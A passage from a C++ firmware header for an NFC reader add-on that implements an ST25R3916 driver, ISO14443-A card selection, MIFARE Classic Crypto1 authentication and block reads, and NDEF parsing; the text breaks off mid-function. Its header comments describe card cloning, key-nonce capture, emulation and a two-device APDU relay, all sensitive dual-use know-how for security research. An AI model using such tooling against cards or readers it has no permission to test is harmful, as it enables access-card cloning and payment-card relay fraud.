#pragma once
// Cap NFC - ST25R3916 NFC reader on the M5Stack Cap HAT (SPI, shared bus with
// CC1101 sub-GHz + SD, SPI_MODE1, NFC_CS=6/NFC_IRQ=4/CC_CS=5). Faithful port of
// V1 nfcMenu() (ino:52976) + the ST25R driver (ino:49158-49706). This pass
// ports the chip driver + the 14-item menu chrome + "Read Tag" identification
// (UID / ATQA / SAK / type via ISO14443-A anticollision), byte-exact.
//
// DEFERRED to follow-up passes (each is large; precise V1 refs so it is not a
// rushed stub):
//   - MIFARE Classic read-all + Crypto1 (V1 nfc_mifare_read_all @50238,
//     c1_* @50369-50767, nfc_mifare_auth_crypto1 @50767)
//   - Ultralight/NTAG page read + NDEF parse (nfc_ul_read_pages @51049,
//     nfc_parse_ndef @51065) and NDEF write (nfc_write_ndef_verified @51211)
//   - EMV reader (nfc_transceive_apdu @49404, emv_* @49706-50127)
//   - Write Clone / Write UID / magic (nfc_magic_* @50618)
//   - DESFire (src/nfc_desfire.h), ISO15693/FeliCa (src/nfc_iso15693_felica.h),
//     Amiibo (src/nfc_amiibo.h), Calypso (src/nfc_calypso.h), ST25TB
//     (src/nfc_st25tb.h), .nfc Flipper export (src/nfc_flipper_fmt.h),
//     Saved Tags browser.
//
// TARGET MODE (card emulation / relay) — PORTED (this pass). ST25R3916 passive
// target driver (emul_start/poll/stop/tx/tx_isodep, V1 ino:51383-51498) +
// mfkey32 reader-nonce capture (V1 src/nfc_mfemul.h). Wired into Relay/Emul
// (UID + self-contained ISO-DEP tag) and mfkey.
//
// ESP-NOW A<->B APDU RELAY (jalon 3) — PORTED (this pass). Faithful mirror of the
// V1 relay subsystem (ino:51510-51921, 54604-54895): RLY_* protocol constants,
// the fragmented/dup-safe ESP-NOW transport (rly_bcast / rly_on_recv / rly_send /
// rly_begin), nfc_build_emul_ats, relay_service_iblock (B-side I-block forwarder),
// the VirtCard profile table (vcard_name/ident/response + VC_NPROF / emv_full_
// response), and the four roles (Emul capture, Reader A, Emul B, VirtCard A) wired
// into the Relay/Emul menu as V1 exposes them. ESP-NOW rides the WiFi stack via the
// RadioArbiter (acquire(WIFI) in rly_begin, release in rly_end). The V1 WiFi/TCP "APK"
// transport twin (rly_transport==1, wtcp_*/wifi_rx_task + captive "app-opener" portal,
// ino:54455-54603) is ALSO ported now: rly_send routes to TCP when rly_transport==1,
// wifi_rx_task fills the SAME rly_* reassembly buffers the ESP-NOW path uses, and the
// relay-link picker (APK vs Dual) + relayEmulApk() wire it into the menu. The AP/TCP
// server come up through the RadioArbiter (acquire WIFI / release on exit).
// Still deferred: Amiibo NTAG215 emulation.
//
// Board note: the HAT pins are hard-coded here (V1 values). TODO(board): add
// pins.nfc_cs / pins.nfc_irq / pins.hat_cs (CC_CS) to board.h and read them.
#include <Arduino.h>
#include <SPI.h>
#include <vector>         // std::vector<String> line lists in the vendored card-tech UIs
#include <esp_random.h>   // esp_random() for the MIFARE auth NR
#include <WiFi.h>         // ESP-NOW relay transport rides the WiFi STA stack
#include <esp_now.h>      // jalon-3 A<->B APDU relay (RLY_* protocol below)
#include <esp_wifi.h>     // esp_wifi_set_channel (fixed ESP-NOW channel, V1 rly_begin)
#include <DNSServer.h>    // APK transport: captive "app-opener" portal (V1 ino:54480)
#include "../../core/module.h"
#include "../../core/storage.h"
#include "../../core/board.h"   // board().input for the read-all abort poll
#include "../../core/theme.h"
#include "../../core/radio.h"   // RadioArbiter: ESP-NOW relay acquires Radio::WIFI
#include "../../core/layout.h"  // responsive helpers (lay::px / lay::body / lay::title)
#include "../../core/scaled_display.h"
#include "../../core/sd_card.h"                  // global SD (mounted by Storage::begin) for vendored dump I/O
#include "mbedtls/aes.h"         // DESFire AES auth (vendored nfc_desfire.h); include here so its
                                 // in-namespace re-include is a guarded no-op (keeps C linkage global)
#include "vendor/nfc_flipper_fmt.h"   // Flipper .nfc parser (fnfc_parse) for vendored Amiibo loader

namespace evil {
namespace nfc_hat {

#if defined(BOARD_PAPERMONO)
static constexpr int     NFC_IRQ  = 6;      // reader soldered on the board, on its internal I2C bus
static constexpr uint8_t NFC_ADDR = 0x50;
#else
// ---- HAT pins (V1: CC_CS=5, NFC_CS=6, NFC_IRQ=4; shared default SPI bus) ----
static constexpr int CC_CS   = 5;   // CC1101 CS - raised while the NFC chip is addressed
static constexpr int NFC_CS  = 6;
static constexpr int NFC_IRQ = 4;
#endif

// ---- ST25R3916 registers (V1 ino:49168) ----
enum {
  NFC_IO_CFG1 = 0x00, NFC_IO_CFG2 = 0x01, NFC_OP_CTRL = 0x02, NFC_MODE_DEF = 0x03,
  NFC_BIT_RATE = 0x04, NFC_ISO14443A = 0x05, NFC_PASS_TGT = 0x08, NFC_AUX_DEF = 0x0A,
  NFC_RX_CONF1 = 0x0B, NFC_MASK_RX_TMR = 0x0F,
  NFC_NRT1 = 0x10, NFC_MASK_IRQ = 0x16, NFC_MASK_TIMER = 0x17, NFC_MASK_TARGET = 0x19,
  NFC_IRQ_MAIN = 0x1A, NFC_IRQ_TIMER = 0x1B, NFC_IRQ_ERR = 0x1C, NFC_IRQ_TGT = 0x1D,
  NFC_FIFO_STA1 = 0x1E, NFC_TX_BYTES1 = 0x22, NFC_ANT_TUNE1 = 0x26, NFC_ANT_TUNE2 = 0x27,
  NFC_TX_DRIVER = 0x28, NFC_PT_MOD = 0x29, NFC_IC_ID = 0x3F,
};
enum {  // SPI opcodes
  NFC_OP_READ = 0x40, NFC_OP_FIFO_W = 0x80, NFC_PT_A_LOAD = 0xA0,
  NFC_PT_F_LOAD = 0xA8, NFC_PT_TSN_LOAD = 0xAC, NFC_OP_FIFO_R = 0x9F,
};
enum {  // direct commands
  NFC_CMD_SET_DEFAULT = 0xC1, NFC_CMD_STOP_ALL = 0xC2, NFC_CMD_TX_CRC = 0xC4,
  NFC_CMD_TX_NO_CRC = 0xC5, NFC_CMD_TX_WUPA = 0xC7, NFC_CMD_FIELD_ON = 0xC8,
  NFC_CMD_GOTO_SENSE = 0xCD, NFC_CMD_RESET_GAIN = 0xD5, NFC_CMD_CLEAR_FIFO = 0xDB,
};

static bool    s_opened = false;
static bool    s_fast   = false;   // V1 g_nfc_fast

struct CardInfo { uint8_t uid[10]; int uid_len; uint16_t atqa; uint8_t sak; bool valid; };

#if defined(BOARD_PAPERMONO)
// ---- low-level I2C: same registers and opcodes as over SPI, the opcode follows the address ----
inline void bus_w(uint8_t op, const uint8_t* d = nullptr, int n = 0) { boardI2cWrite(NFC_ADDR, &op, 1, d, n); }
inline void bus_r(uint8_t op, uint8_t* out, int n) { memset(out, 0, n); boardI2cRead(NFC_ADDR, &op, 1, out, n); }
inline void cmd(uint8_t c) { bus_w(c); }
inline void rr_n(uint8_t reg, uint8_t* out, int n) { bus_r(NFC_OP_READ | (reg & 0x3F), out, n); }
inline uint8_t rr(uint8_t reg) { uint8_t v; rr_n(reg, &v, 1); return v; }
inline void wr(uint8_t reg, uint8_t val) { bus_w(reg & 0x3F, &val, 1); }
// Register Space B access (0xFB prefix) — needed for AUX_MOD and CORR_CONF1/2.
inline void wr_b(uint8_t reg, uint8_t val) { const uint8_t d[2] = {(uint8_t)(reg & 0x3F), val}; bus_w(0xFB, d, 2); }
inline uint8_t rr_b(uint8_t reg) { const uint8_t h[2] = {0xFB, (uint8_t)(NFC_OP_READ | (reg & 0x3F))}; uint8_t v = 0; boardI2cRead(NFC_ADDR, h, 2, &v, 1); return v; }
inline void fifo_w(const uint8_t* d, int len) { bus_w(NFC_OP_FIFO_W, d, len); }
inline void fifo_raw(uint8_t* out, int n) { bus_r(NFC_OP_FIFO_R, out, n); }
#else
// ---- low-level SPI (byte-exact V1 ino:49222) ----
inline void sel()   { digitalWrite(CC_CS, HIGH); SPI.beginTransaction(SPISettings(5000000, MSBFIRST, SPI_MODE1)); digitalWrite(NFC_CS, LOW); }
inline void desel() { digitalWrite(NFC_CS, HIGH); SPI.endTransaction(); }
inline void xfer(const uint8_t* tx, uint8_t* rx, int len) { sel(); for (int i = 0; i < len; i++) rx[i] = SPI.transfer(tx[i]); desel(); }
inline void cmd(uint8_t c) { sel(); SPI.transfer(c); desel(); }
inline uint8_t rr(uint8_t reg) { uint8_t tx[2] = {(uint8_t)(NFC_OP_READ | (reg & 0x3F)), 0}, rx[2]; xfer(tx, rx, 2); return rx[1]; }
inline void wr(uint8_t reg, uint8_t val) { uint8_t tx[2] = {(uint8_t)(reg & 0x3F), val}, rx[2]; xfer(tx, rx, 2); }
// Register Space B access (0xFB prefix) — needed for AUX_MOD and CORR_CONF1/2.
inline void wr_b(uint8_t reg, uint8_t val) { sel(); SPI.transfer(0xFB); SPI.transfer(reg & 0x3F); SPI.transfer(val); desel(); }
inline uint8_t rr_b(uint8_t reg) { sel(); SPI.transfer(0xFB); SPI.transfer(NFC_OP_READ | (reg & 0x3F)); uint8_t v = SPI.transfer(0x00); desel(); return v; }
inline void fifo_w(const uint8_t* d, int len) { sel(); SPI.transfer(NFC_OP_FIFO_W); for (int i = 0; i < len; i++) SPI.transfer(d[i]); desel(); }
inline void rr_n(uint8_t reg, uint8_t* out, int n) { sel(); SPI.transfer(NFC_OP_READ | (reg & 0x3F)); for (int i = 0; i < n; i++) out[i] = SPI.transfer(0x00); desel(); }   // n registers in one go
inline void fifo_raw(uint8_t* out, int n) { sel(); SPI.transfer(NFC_OP_FIFO_R); for (int i = 0; i < n; i++) out[i] = SPI.transfer(0x00); desel(); }
#endif
inline int fifo_r(uint8_t* buf, int maxlen) {
  int n = rr(NFC_FIFO_STA1);
  n |= ((rr(NFC_FIFO_STA1 + 1) >> 6) & 0x03) << 8;
  if (n <= 0 || n > maxlen) n = (n < maxlen) ? n : maxlen;
  if (n <= 0) return 0;
  fifo_raw(buf, n);
  return n;
}
inline void set_tx_len(int nbytes) { int v = nbytes << 3; wr(NFC_TX_BYTES1, (v >> 8) & 0xFF); wr(NFC_TX_BYTES1 + 1, v & 0xFF); }

// ---- chip open / close (byte-exact V1 ino:49567) ----
inline bool open() {
  if (s_opened) return true;
#if defined(BOARD_PAPERMONO)
  boardNfcPower(true); delay(120);
#else
  // Init the HAT SPI bus (SCK40/MISO39/MOSI14, the SD/HAT bus) before any transfer.
  // Without this the global SPI is not bound to the HAT pins and SPI.transfer() hangs
  // (cap_subghz works because it begins its own HSPI instance with these pins).
  SPI.begin(40, 39, 14, NFC_CS);
  pinMode(CC_CS, OUTPUT); digitalWrite(CC_CS, HIGH);
  pinMode(NFC_CS, OUTPUT); digitalWrite(NFC_CS, HIGH);
#endif
  pinMode(NFC_IRQ, INPUT);
  uint8_t ic = rr(NFC_IC_ID);
  bool present = (ic & 0xF8) == 0x28;
  if (!present) { delay(50); ic = rr(NFC_IC_ID); present = (ic & 0xF8) == 0x28; }
  Serial.printf("[CAPNFC] ST25R3916 ic=0x%02X %s\n", ic, present ? "OK" : "absent");
#if defined(BOARD_PAPERMONO)
  if (!present) { boardNfcPower(false); return false; }
  cmd(NFC_CMD_STOP_ALL); cmd(NFC_CMD_SET_DEFAULT);
  // From M5Stack's own driver (M5Unit-NFC), for this chip on I2C with a 3.3 V supply: overheat threshold,
  // I2C hold time for 400 kHz, 3.3 V range, antenna tuning outputs on.
  { const uint8_t tj[2] = {0x04, 0x10}; bus_w(0xFC, tj, 2); }
  wr(NFC_IO_CFG1, 0x17); wr(0x2A, 0x80); wr(NFC_IO_CFG2, 0xA4); wr(0x2A, 0x00);
  wr(NFC_TX_DRIVER, 0xD0); wr(NFC_PT_MOD, 0x5F);
#else
  if (!present) return false;
  cmd(NFC_CMD_STOP_ALL); cmd(NFC_CMD_SET_DEFAULT);
  wr(NFC_IO_CFG1, 0x07); wr(NFC_IO_CFG2, 0x04); wr(NFC_TX_DRIVER, 0xD0); wr(NFC_PT_MOD, 0x0F);
#endif
  wr(NFC_ANT_TUNE1, 0x82); wr(NFC_ANT_TUNE2, 0x82);
  wr(NFC_RX_CONF1, 0x04); wr(0x0C, 0xBD); wr(0x0D, 0x00); wr(0x0E, 0x00);
  wr(0x14, 0x51); wr(0x15, 0x00); wr(0x3E, 0x01);
  cmd(0xC3); delay(6); cmd(NFC_CMD_CLEAR_FIFO);
  wr(NFC_OP_CTRL, rr(NFC_OP_CTRL) | 0x80); delay(10);
#if defined(BOARD_PAPERMONO)
  cmd(0xD6); delay(5);   // adjust the regulators to the supply
#endif
  wr(NFC_MODE_DEF, 0x09); wr(NFC_BIT_RATE, 0x00); wr(NFC_ISO14443A, 0x00);
  cmd(NFC_CMD_RESET_GAIN);
  cmd(NFC_CMD_CLEAR_FIFO); wr(NFC_OP_CTRL, 0x80 | 0x40 | 0x08); delay(20);
  cmd(NFC_CMD_FIELD_ON); delay(100);
  s_opened = true;
  return true;
}
inline void close() {
  if (!s_opened) return;
  cmd(NFC_CMD_STOP_ALL);
  wr(NFC_OP_CTRL, 0x80);   // field off, oscillator (en) kept on (V1 nfc_close)
#if defined(BOARD_PAPERMONO)
  boardNfcPower(false);
#endif
  s_opened = false;
}

// ---- card activate: WUPA + anticollision + SELECT (byte-exact V1 ino:49489) ----
inline CardInfo activate() {
  CardInfo card = {};
  if (!s_opened) return card;
  cmd(NFC_CMD_STOP_ALL); cmd(NFC_CMD_RESET_GAIN);
  wr(NFC_ISO14443A, rr(NFC_ISO14443A) & ~0xC0);
  rr(0x1A); rr(0x1B); rr(NFC_IRQ_ERR); rr(NFC_IRQ_TGT);
  cmd(NFC_CMD_CLEAR_FIFO);
  wr(NFC_AUX_DEF, rr(NFC_AUX_DEF) | 0x80);
  set_tx_len(0); cmd(NFC_CMD_TX_WUPA);
  delay(s_fast ? 3 : 10);
  if (rr(NFC_FIFO_STA1) < 2) return card;
  uint8_t atqa[2]; fifo_r(atqa, 2); card.atqa = atqa[0] | (atqa[1] << 8);

  int uid_pos = 0;
  for (int level = 1; level <= 3; level++) {
    uint8_t sel_cmd = 0x93 + (level - 1) * 2;
    rr(0x1A); rr(0x1B); rr(NFC_IRQ_ERR); rr(NFC_IRQ_TGT);
    cmd(NFC_CMD_CLEAR_FIFO); wr(NFC_ISO14443A, 0x01);
    wr(NFC_AUX_DEF, rr(NFC_AUX_DEF) & 0x7F);
    uint8_t ac[2] = {sel_cmd, 0x20}; fifo_w(ac, 2); set_tx_len(2); cmd(NFC_CMD_TX_NO_CRC);
    delay(s_fast ? 8 : 30);
    if (rr(NFC_FIFO_STA1) < 5) return card;
    uint8_t resp[5]; fifo_r(resp, 5);
    uint8_t bcc = 0; for (int i = 0; i < 5; i++) bcc ^= resp[i];
    if (bcc != 0) return card;
    bool cascade = (resp[0] == 0x88);
    rr(0x1A); rr(0x1B); rr(NFC_IRQ_ERR); rr(NFC_IRQ_TGT);
    cmd(NFC_CMD_CLEAR_FIFO); wr(NFC_ISO14443A, 0x00);
    uint8_t sf[7] = {sel_cmd, 0x70, resp[0], resp[1], resp[2], resp[3], resp[4]};
    fifo_w(sf, 7);
    int v = 7 << 3; wr(NFC_TX_BYTES1, (v >> 8) & 0xFF); wr(NFC_TX_BYTES1 + 1, v & 0xFF);
    cmd(NFC_CMD_TX_CRC);
    delay(s_fast ? 5 : 20);
    int fn = rr(NFC_FIFO_STA1); if (fn < 1) return card;
    uint8_t sak[3]; fifo_r(sak, fn < 3 ? fn : 3); card.sak = sak[0];
    if (cascade) { memcpy(card.uid + uid_pos, resp + 1, 3); uid_pos += 3; }
    else         { memcpy(card.uid + uid_pos, resp, 4);     uid_pos += 4; }
    if (!(card.sak & 0x04)) break;
  }
  card.uid_len = uid_pos; card.valid = true;
  return card;
}

inline const char* typeName(const CardInfo& c) {
  if (c.sak == 0x08) return "MIFARE Classic 1K";
  if (c.sak == 0x18) return "MIFARE Classic 4K";
  if (c.sak == 0x09) return "MIFARE Mini";
  if (c.sak == 0x00) return "Ultralight/NTAG";
  if (c.sak == 0x20) return "ISO14443-4";
  if (c.sak == 0x28) return "JCOP/SmartMX";
  return "Unknown";
}

// ===== MIFARE Classic (Crypto1) + Ultralight/NTAG, byte-exact V1 =====
static constexpr int NFC_TIMER_EMV = 0x12;

// --- byte-level transceive (V1 nfc_transceive normal path, ino:49305) ---
inline uint8_t* transceive(const uint8_t* tx, int tx_len, int* rx_len, int timeout_ms) {
  static uint8_t rx_buf[512];
  *rx_len = 0;
  // Negative timeout = chained read (EMV R(ACK) continuation / S(WTX) / AFL READ
  // RECORD): V1 nfc_transceive skips STOP_ALL/RESET_GAIN/NRT-reconfig/IRQ-clear so
  // the field+timer stay live between fragments. The millis() loop below still
  // enforces the software timeout, so multi-fragment records (>256B) don't get the
  // transceiver reset mid-chain. Normal (>=0) path is unchanged.
  bool chained = timeout_ms < 0;
  int to = chained ? -timeout_ms : timeout_ms;
  if (!chained) {
    cmd(NFC_CMD_STOP_ALL); cmd(NFC_CMD_RESET_GAIN);
    uint8_t tmr = rr(NFC_TIMER_EMV);
    int step = (tmr & 0x01) ? 4096 : 64;
    uint32_t nrt = (uint32_t)(to < 1 ? 1 : to) * 13560UL / step; if (nrt > 0xFFFF) nrt = 0xFFFF;
    wr(NFC_NRT1, (nrt >> 8) & 0xFF); wr(NFC_NRT1 + 1, nrt & 0xFF);
    wr(NFC_ISO14443A, 0x00);
    wr(NFC_AUX_DEF, rr(NFC_AUX_DEF) & 0x7F);
    rr(0x1A); rr(0x1B); rr(NFC_IRQ_ERR); rr(NFC_IRQ_TGT);
  }
  cmd(NFC_CMD_CLEAR_FIFO);
  fifo_w(tx, tx_len);
  int txbits = tx_len << 3;
  wr(NFC_TX_BYTES1, (txbits >> 8) & 0xFF); wr(NFC_TX_BYTES1 + 1, txbits & 0xFF);
  cmd(NFC_CMD_TX_CRC);
  unsigned long dl = millis() + to + 10; bool txe = false, rxe = false;
  while (millis() < dl) {
    uint8_t m = rr(0x1A), t = rr(0x1B), e = rr(NFC_IRQ_ERR);
    if (m & 0x08) txe = true;
    if (m & 0x10) { rxe = true; break; }
    if (m & 0x04) { rxe = true; break; }
    if (t & 0x40) break; if (e & 0x0F) break;
    delayMicroseconds(200);
  }
  if (txe && !rxe) { unsigned long r2 = millis() + to;
    while (millis() < r2) { uint8_t m = rr(0x1A), t = rr(0x1B);
      if (m & 0x10) break; if (m & 0x04) break; if (t & 0x40) break; delayMicroseconds(200); } }
  int n = rr(NFC_FIFO_STA1); n |= ((rr(NFC_FIFO_STA1 + 1) >> 6) & 0x03) << 8;
  if (n > 0 && n <= 512) { *rx_len = fifo_r(rx_buf, n < 512 ? n : 512); return rx_buf; }
  return nullptr;
}

// --- Crypto1 LFSR (V1 ino:50353, ported from Raspyjack) ---
#define C1_LF_POLY_ODD  0x29CE5CUL
#define C1_LF_POLY_EVEN 0x870804UL
static const uint8_t C1_ODD_PARITY[256] = {
  1,0,0,1,0,1,1,0,0,1,1,0,1,0,0,1,0,1,1,0,1,0,0,1,1,0,0,1,0,1,1,0,
  0,1,1,0,1,0,0,1,1,0,0,1,0,1,1,0,1,0,0,1,0,1,1,0,0,1,1,0,1,0,0,1,
  0,1,1,0,1,0,0,1,1,0,0,1,0,1,1,0,1,0,0,1,0,1,1,0,0,1,1,0,1,0,0,1,
  1,0,0,1,0,1,1,0,0,1,1,0,1,0,0,1,0,1,1,0,1,0,0,1,1,0,0,1,0,1,1,0,
  0,1,1,0,1,0,0,1,1,0,0,1,0,1,1,0,1,0,0,1,0,1,1,0,0,1,1,0,1,0,0,1,
  1,0,0,1,0,1,1,0,0,1,1,0,1,0,0,1,0,1,1,0,1,0,0,1,1,0,0,1,0,1,1,0,
  1,0,0,1,0,1,1,0,0,1,1,0,1,0,0,1,0,1,1,0,1,0,0,1,1,0,0,1,0,1,1,0,
  0,1,1,0,1,0,0,1,1,0,0,1,0,1,1,0,1,0,0,1,0,1,1,0,0,1,1,0,1,0,0,1,
};
inline uint8_t c1_even_parity32(uint32_t v){ v^=v>>16; v^=v>>8; return 1 - C1_ODD_PARITY[v&0xFF]; }
inline uint8_t c1_filter(uint32_t x){ uint32_t o=(0xF22C0UL>>(x&0xF))&16; o|=(0x6C9C0UL>>((x>>4)&0xF))&8;
  o|=(0x3C8B0UL>>((x>>8)&0xF))&4; o|=(0x1E458UL>>((x>>12)&0xF))&2; o|=(0x0D938UL>>((x>>16)&0xF))&1;
  return (0xEC57E80AUL>>o)&1; }
inline uint32_t c1_swapendian32(uint32_t x){ x=((x>>8)&0x00FF00FF)|((x&0x00FF00FF)<<8); return (x>>16)|(x<<16); }
struct Crypto1State { uint32_t odd, even; };
static Crypto1State mf_crypto; static bool mf_auth_active = false;
inline void c1_init(Crypto1State& c, uint64_t key){ c.odd=0; c.even=0;
  for (int i=47;i>0;i-=2){ c.odd=((c.odd<<1)|((key>>((i-1)^7))&1))&0xFFFFFF; c.even=((c.even<<1)|((key>>(i^7))&1))&0xFFFFFF; } }
inline uint8_t c1_bit(Crypto1State& c, uint8_t inp, bool enc){ uint8_t out=c1_filter(c.odd);
  uint32_t feed=(out&(enc?1:0)); feed^=(inp&1); feed^=C1_LF_POLY_ODD&c.odd; feed^=C1_LF_POLY_EVEN&c.even;
  c.even=((c.even<<1)|c1_even_parity32(feed))&0xFFFFFF; uint32_t t=c.odd; c.odd=c.even; c.even=t; return out; }
inline uint8_t c1_byte(Crypto1State& c, uint8_t inp, bool enc){ uint8_t o=0; for(int i=0;i<8;i++) o|=c1_bit(c,(inp>>i)&1,enc)<<i; return o; }
inline uint32_t c1_word(Crypto1State& c, uint32_t inp, bool enc){ uint32_t o=0; for(int i=0;i<32;i++) o|=(uint32_t)c1_bit(c,(inp>>(i^24))&1,enc)<<(24^i); return o; }
inline uint32_t c1_prng_successor(uint32_t x, int n){ x=c1_swapendian32(x);
  for(int i=0;i<n;i++) x=((x>>1)|((((x>>16)^(x>>18)^(x>>19)^(x>>21))&1)<<31)); return c1_swapendian32(x); }
inline uint16_t c1_iso14443a_crc(const uint8_t* d, int len){ uint16_t crc=0x6363;
  for(int i=0;i<len;i++){ uint8_t b=d[i]^(crc&0xFF); b^=(b<<4)&0xFF; crc=(crc>>8)^((uint16_t)b<<8)^((uint16_t)b<<3)^(b>>4); } return crc; }
inline int c1_pack_with_parity(const uint8_t* data, const uint8_t* parity, int count, uint8_t* out){
  int total=0, mx=(count*9+7)/8; memset(out,0,mx);
  for(int i=0;i<count;i++){ for(int b=0;b<8;b++){ if((data[i]>>b)&1) out[total/8]|=(1<<(total%8)); total++; }
    if(parity[i]&1) out[total/8]|=(1<<(total%8)); total++; } return total; }

// --- MIFARE auth + read (V1 ino:50767 / 50396), byte-exact ---
inline bool mifare_auth(const CardInfo& card, uint8_t block, const uint8_t* key6){
  cmd(NFC_CMD_STOP_ALL); cmd(NFC_CMD_RESET_GAIN);
  rr(0x1A); rr(0x1B); rr(NFC_IRQ_ERR); rr(NFC_IRQ_TGT); cmd(NFC_CMD_CLEAR_FIFO);
  wr(NFC_ISO14443A, 0x00); wr(NFC_AUX_DEF, rr(NFC_AUX_DEF) | 0x80);
  uint8_t ac[2] = {0x60, block}; fifo_w(ac, 2); set_tx_len(2); cmd(NFC_CMD_TX_CRC);
  unsigned long dl = millis() + 50;
  while (millis() < dl) { uint8_t irq = rr(0x1A); if (irq & 0x10) break; if (irq & 0x04) break; delayMicroseconds(200); }
  int n = rr(NFC_FIFO_STA1); if (n < 4) return false;
  uint8_t nb[4]; fifo_r(nb, 4);
  uint32_t nt = ((uint32_t)nb[0]<<24)|((uint32_t)nb[1]<<16)|((uint32_t)nb[2]<<8)|nb[3];
  uint32_t cuid = ((uint32_t)card.uid[0]<<24)|((uint32_t)card.uid[1]<<16)|((uint32_t)card.uid[2]<<8)|card.uid[3];
  uint64_t k=0; for(int i=0;i<6;i++) k=(k<<8)|key6[i];
  Crypto1State cr; c1_init(cr,k); c1_word(cr, nt^cuid, false);
  uint8_t nr[4]; for(int i=0;i<4;i++) nr[i]=(uint8_t)(esp_random()>>(i*8));
  uint8_t enr[4],pnr[4]; for(int i=0;i<4;i++){ enr[i]=c1_byte(cr,nr[i],false)^nr[i]; pnr[i]=(c1_filter(cr.odd)^C1_ODD_PARITY[nr[i]])&1; }
  uint32_t ar=c1_prng_successor(nt,32); uint8_t ea[4],pa[4];
  for(int i=0;i<4;i++){ ar=c1_prng_successor(ar,8); uint8_t ab=ar&0xFF; ea[i]=c1_byte(cr,0,false)^ab; pa[i]=(c1_filter(cr.odd)^C1_ODD_PARITY[ab])&1; }
  uint8_t d8[8],p8[8]; memcpy(d8,enr,4); memcpy(d8+4,ea,4); memcpy(p8,pnr,4); memcpy(p8+4,pa,4);
  uint8_t packed[12]; int tb=c1_pack_with_parity(d8,p8,8,packed); int pb=(tb+7)/8;
  rr(0x1A); rr(0x1B); rr(NFC_IRQ_ERR); rr(NFC_IRQ_TGT); cmd(NFC_CMD_CLEAR_FIFO);
  uint8_t iso=rr(NFC_ISO14443A); wr(NFC_ISO14443A, iso|0xC0);
  fifo_w(packed, pb); wr(NFC_TX_BYTES1,(tb>>8)&0xFF); wr(NFC_TX_BYTES1+1,tb&0xFF); cmd(NFC_CMD_TX_NO_CRC);
  dl=millis()+50; bool txe=false,rxe=false;
  while(millis()<dl){ uint8_t irq=rr(0x1A); if(irq&0x08) txe=true; if(irq&0x10){rxe=true;break;}
    if(txe&&!rxe){ uint8_t t=rr(0x1B); if(t&0x40) break; } delayMicroseconds(200); }
  n=rr(NFC_FIFO_STA1);
  if(n>=4){ uint8_t at[8]; fifo_r(at, n<8?n:8); c1_word(cr,0,false); mf_crypto=cr; mf_auth_active=true; return true; }
  mf_auth_active=false; return false;
}
inline int mifare_read_block(uint8_t block, uint8_t* out16){
  if(!mf_auth_active){ uint8_t c[2]={0x30,block}; int rl; uint8_t* r=transceive(c,2,&rl,100);
    if(r&&rl>=16){ memcpy(out16,r,16); return 16; } return 0; }
  uint8_t plain[4]={0x30,block,0,0}; uint16_t crc=c1_iso14443a_crc(plain,2); plain[2]=crc&0xFF; plain[3]=(crc>>8)&0xFF;
  uint8_t enc[4],par[4]; for(int i=0;i<4;i++){ uint8_t ks=c1_byte(mf_crypto,0,false); enc[i]=ks^plain[i]; par[i]=(c1_filter(mf_crypto.odd)^C1_ODD_PARITY[plain[i]])&1; }
  uint8_t packed[8]; int tb=c1_pack_with_parity(enc,par,4,packed); int pl=(tb+7)/8;
  rr(0x1A); rr(0x1B); rr(NFC_IRQ_ERR); rr(NFC_IRQ_TGT); cmd(NFC_CMD_CLEAR_FIFO);
  uint8_t iso=rr(NFC_ISO14443A); wr(NFC_ISO14443A, iso|0xC0);
  fifo_w(packed,pl); wr(NFC_TX_BYTES1,(tb>>8)&0xFF); wr(NFC_TX_BYTES1+1,tb&0xFF); cmd(NFC_CMD_TX_NO_CRC);
  unsigned long dl=millis()+50; bool txe=false;
  while(millis()<dl){ uint8_t irq=rr(0x1A); if(irq&0x08) txe=true; if(irq&0x10) break; if(txe){ uint8_t t=rr(0x1B); if(t&0x40) break; } delayMicroseconds(200); }
  int n=rr(NFC_FIFO_STA1); wr(NFC_ISO14443A, iso&~0xC0); if(n==0) return 0;
  uint8_t raw[32]; int rl=n<32?n:32; fifo_r(raw,rl);
  uint8_t ed[20]; int ec=0,bp=0;
  for(int i=0;i<18 && bp+8<=rl*8;i++){ uint8_t bv=0; for(int b=0;b<8;b++){ int bi=(bp+b)/8, bt=(bp+b)%8; if(raw[bi]&(1<<bt)) bv|=(1<<b);} ed[ec++]=bv; bp+=9; }
  if(ec<16) return 0;
  for(int i=0;i<ec&&i<18;i++){ uint8_t ks=c1_byte(mf_crypto,0,false); if(i<16) out16[i]=ks^ed[i]; }
  return 16;
}

// --- Ultralight/NTAG read + NDEF parse (V1 ino:51049/51065) ---
inline int ul_read_pages(uint8_t* buf, int max_pages){ int total=0;
  for(int pg=0;pg<max_pages;pg+=4){ uint8_t c[2]={0x30,(uint8_t)pg}; int rl; uint8_t* r=transceive(c,2,&rl,100);
    if(!r||rl<16) break; int cp=(4<(max_pages-pg))?4:(max_pages-pg); memcpy(buf+pg*4,r,cp*4); total+=cp; } return total; }
// Decode a well-known URI record payload (prefix byte + rest) into out. V1 prefix table.
inline int ndef_uri_out(const uint8_t* pl, int pll, char* out, int out_len){
  static const char* px[]={"","http://www.","https://www.","http://","https://","tel:","mailto:","ftp://anonymous:anonymous@ftp.","ftp://ftp.","ftps://","sftp://"};
  int p=(pll>0&&pl[0]<11)?pl[0]:0; int w=snprintf(out,out_len,"%s",px[p]); int rem=pll-1; if(rem>out_len-w-1) rem=out_len-w-1;
  if(rem>0){ memcpy(out+w,pl+1,rem); out[w+rem]=0; } else out[w]=0; return 1; }
// Decode a Text record payload (status byte + lang + UTF-8 text) into out.
inline int ndef_text_out(const uint8_t* pl, int pll, char* out, int out_len){
  uint8_t ll=pl[0]&0x3F; int ts=1+ll; int txl=pll-ts; if(txl>out_len-1) txl=out_len-1;
  if(txl>0){ memcpy(out,pl+ts,txl); out[txl]=0; return 2; } out[0]=0; return 0; }
inline int parse_ndef(const uint8_t* pages, int num_pages, char* out, int out_len){
  if(num_pages<5) return 0; const uint8_t* data=pages+4*4; int dl=(num_pages-4)*4; int pos=0;
  while(pos<dl-2){ if(data[pos]==0x03){pos++;break;} if(data[pos]==0x00){pos++;continue;} if(data[pos]==0xFE) return 0; pos+=2+data[pos+1]; }
  if(pos>=dl-2) return 0; int nl=data[pos++]; if(nl==0||pos+nl>dl) return 0;
  const uint8_t* rec=data+pos; if(nl<4) return 0; uint8_t tnf=rec[0]&0x07; int tl=rec[1], pll=rec[2];
  int po=3+tl; if(po+pll>nl) return 0; const uint8_t* pl=rec+po;
  if(tnf==0x01&&tl==1&&rec[3]=='U') return ndef_uri_out(pl,pll,out,out_len);          // URI (http/https/tel:/mailto:/ftp)
